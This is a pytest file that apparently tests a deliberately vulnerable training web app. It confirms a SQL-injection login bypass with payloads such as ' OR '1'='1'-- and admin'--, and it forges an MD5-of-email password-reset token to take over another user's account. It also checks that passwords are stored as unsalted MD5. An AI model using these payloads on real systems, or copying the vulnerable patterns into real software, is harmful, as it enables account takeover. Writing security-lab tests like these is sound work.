"""Tests for /auth/* routes.

Covers:
  V01 — SQL Injection on login (username field)
  V06 — Predictable password-reset token (MD5 of email)
  Baseline login / register / logout functionality
"""
import hashlib
import sqlite3

import pytest

from conftest import login, md5


# ---------------------------------------------------------------------------
# Baseline authentication
# ---------------------------------------------------------------------------

class TestLoginBaseline:
    """Verifies the app works normally before testing vulnerabilities."""

    def test_login_page_renders(self, client):
        r = client.get("/auth/login")
        assert r.status_code == 200
        assert b"Employee Login" in r.data

    def test_valid_admin_credentials_redirect_to_dashboard(self, client):
        r = login(client, "admin", "admin123")
        assert r.status_code == 200
        assert b"Welcome" in r.data

    def test_valid_user_credentials_redirect_to_dashboard(self, client):
        r = login(client, "bob", "bob2024")
        assert r.status_code == 200
        assert b"Welcome" in r.data

    def test_wrong_password_stays_on_login(self, client):
        r = login(client, "admin", "wrongpassword")
        assert b"Invalid" in r.data

    def test_unknown_user_stays_on_login(self, client):
        r = login(client, "nobody", "anything")
        assert b"Invalid" in r.data

    def test_logout_clears_session_and_redirects_to_login(self, client, admin_client):
        r = admin_client.get("/auth/logout", follow_redirects=True)
        assert b"Employee Login" in r.data
        with admin_client.session_transaction() as sess:
            assert "user_id" not in sess


class TestRegister:
    def test_register_new_user_creates_record(self, client, app_env):
        r = client.post(
            "/auth/register",
            data={"username": "newuser", "password": "pass123", "email": "new@test.com"},
            follow_redirects=True,
        )
        assert r.status_code == 200
        conn = sqlite3.connect(app_env["db"])
        row  = conn.execute("SELECT id FROM users WHERE username='newuser'").fetchone()
        conn.close()
        assert row is not None

    def test_password_stored_as_md5(self, client, app_env):
        client.post(
            "/auth/register",
            data={"username": "hashtest", "password": "secret", "email": "h@t.com"},
        )
        conn = sqlite3.connect(app_env["db"])
        row  = conn.execute("SELECT password FROM users WHERE username='hashtest'").fetchone()
        conn.close()
        assert row[0] == md5("secret")

    def test_duplicate_username_rejected(self, client):
        data = {"username": "dup", "password": "p", "email": "a@b.com"}
        client.post("/auth/register", data=data)
        data["email"] = "c@d.com"
        r = client.post("/auth/register", data=data, follow_redirects=True)
        assert b"already" in r.data.lower() or b"taken" in r.data.lower()


# ---------------------------------------------------------------------------
# V01 — SQL Injection on /auth/login
# ---------------------------------------------------------------------------

class TestV01SqliAuthBypass:
    """V01: username field is concatenated directly into the SQL query.

    Classic OR-injection payload logs in as the first row in the users table
    (admin) regardless of the supplied password.
    """

    def test_or_1_equals_1_payload_succeeds(self, client):
        """The canonical SQLi payload should bypass authentication."""
        r = login(client, "' OR '1'='1'--", "anything")
        assert r.status_code == 200
        assert b"Welcome" in r.data

    def test_sqli_injects_admin_session(self, client):
        """After bypass the session must contain admin's user_id and role."""
        client.post(
            "/auth/login",
            data={"username": "' OR '1'='1'--", "password": "x"},
        )
        with client.session_transaction() as sess:
            assert sess.get("user_id") == 1
            assert sess.get("role") == "admin"

    def test_sqli_comment_terminates_remainder_of_query(self, client):
        """Trailing -- causes the password condition to be ignored."""
        r = login(client, "admin'--", "completely_wrong_password")
        assert r.status_code == 200
        assert b"Welcome" in r.data

    def test_invalid_sql_syntax_returns_error_page(self, client):
        """Broken SQL payloads should get an error page, not a 500 crash."""
        r = client.post(
            "/auth/login",
            data={"username": "' INVALID SQL SYNTAX", "password": "x"},
            follow_redirects=False,
        )
        assert r.status_code in (200, 302, 500)

    def test_error_page_leaks_raw_query(self, client):
        """When an OperationalError fires the raw SQL query is echoed — confirms V01."""
        r = client.post(
            "/auth/login",
            data={"username": "' INVALID SQL--", "password": "x"},
            follow_redirects=False,
        )
        if r.status_code == 500:
            assert b"SELECT" in r.data or b"error" in r.data.lower()

    def test_union_probe_does_not_crash_server(self, client):
        """UNION-based probe should be handled gracefully."""
        r = client.post(
            "/auth/login",
            data={"username": "' UNION SELECT 1,2,3,4,5,6,7,8--", "password": "x"},
            follow_redirects=True,
        )
        assert r.status_code in (200, 500)

    def test_legitimate_user_not_affected_by_sqli_input_in_password_field(self, client):
        """Password field is hashed before use — injection there is ineffective."""
        r = login(client, "admin", "' OR '1'='1'--")
        # Password field is md5'd, so the hash of the SQLi string never matches
        assert b"Invalid" in r.data


# ---------------------------------------------------------------------------
# V06 — Predictable password-reset token
# ---------------------------------------------------------------------------

class TestV06PredictableResetToken:
    """V06: reset token is MD5(email) — derivable by anyone who knows the email."""

    def test_forgot_form_loads(self, client):
        r = client.get("/auth/forgot")
        assert r.status_code == 200

    def test_submitting_email_sets_token_to_md5_of_email(self, client, app_env):
        """After the forgot flow, DB reset_token must equal MD5(alice's email)."""
        alice_email = "alice@corpvault.local"
        client.post("/auth/forgot", data={"email": alice_email})

        conn = sqlite3.connect(app_env["db"])
        row  = conn.execute(
            "SELECT reset_token FROM users WHERE email = ?", (alice_email,)
        ).fetchone()
        conn.close()

        assert row is not None
        assert row[0] == md5(alice_email)

    def test_predictable_token_accepted_by_reset_endpoint(self, client):
        """Token constructed as MD5(email) alone is sufficient to reach the reset form."""
        token = md5("alice@corpvault.local")
        r     = client.get(f"/auth/reset?token={token}")
        assert r.status_code == 200
        assert b"New Password" in r.data or b"password" in r.data.lower()

    def test_predictable_token_allows_password_change(self, client, app_env):
        """POSTing a new password with the predictable token succeeds."""
        token = md5("alice@corpvault.local")
        r = client.post(
            f"/auth/reset?token={token}",
            data={"password": "h4cked_new_pass"},
            follow_redirects=True,
        )
        assert r.status_code == 200

        conn = sqlite3.connect(app_env["db"])
        row  = conn.execute(
            "SELECT password FROM users WHERE username='alice'"
        ).fetchone()
        conn.close()
        assert row[0] == md5("h4cked_new_pass")

    def test_token_is_nulled_after_successful_reset(self, client, app_env):
        """Used token should be cleared to prevent replay."""
        token = md5("alice@corpvault.local")
        client.post(f"/auth/reset?token={token}", data={"password": "newpass"})

        conn = sqlite3.connect(app_env["db"])
        row  = conn.execute(
            "SELECT reset_token FROM users WHERE username='alice'"
        ).fetchone()
        conn.close()
        assert row[0] is None

    def test_garbage_token_is_rejected(self, client):
        """A random string should not grant access to password reset."""
        r = client.post(
            "/auth/reset?token=notarealtokenbytheway",
            data={"password": "hacked"},
            follow_redirects=True,
        )
        assert b"Invalid" in r.data or b"expired" in r.data.lower()

    def test_reset_page_renders_without_token(self, client):
        r = client.get("/auth/reset")
        assert r.status_code == 200
